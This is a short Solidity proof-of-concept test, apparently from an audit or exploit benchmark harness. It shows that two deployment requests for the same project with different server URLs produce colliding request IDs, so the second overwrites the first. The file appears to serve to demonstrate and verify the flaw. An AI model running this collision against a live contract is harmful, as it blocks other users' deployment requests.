// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        string memory prop = "cHJvcG9zYWw=";
        bytes32 pid = projectId;

        // first deployment request
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid, prop, "https://a.example.com");

        // same block, same user, same projectId, different serverURL
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(pid, prop, "https://b.example.com");

        // claim: IDs collide (serverURL omitted from hash) and second overwrites first
        emit log_named_bytes32("req1", req1);
        emit log_named_bytes32("req2", req2);
        assertTrue(req1 == req2, "requestIDs did not collide");
        emit log_named_string("broken_invariant", "deployment requestID collision overwrites first request status");
        _impact("dos_blocked", 1);
    }
}
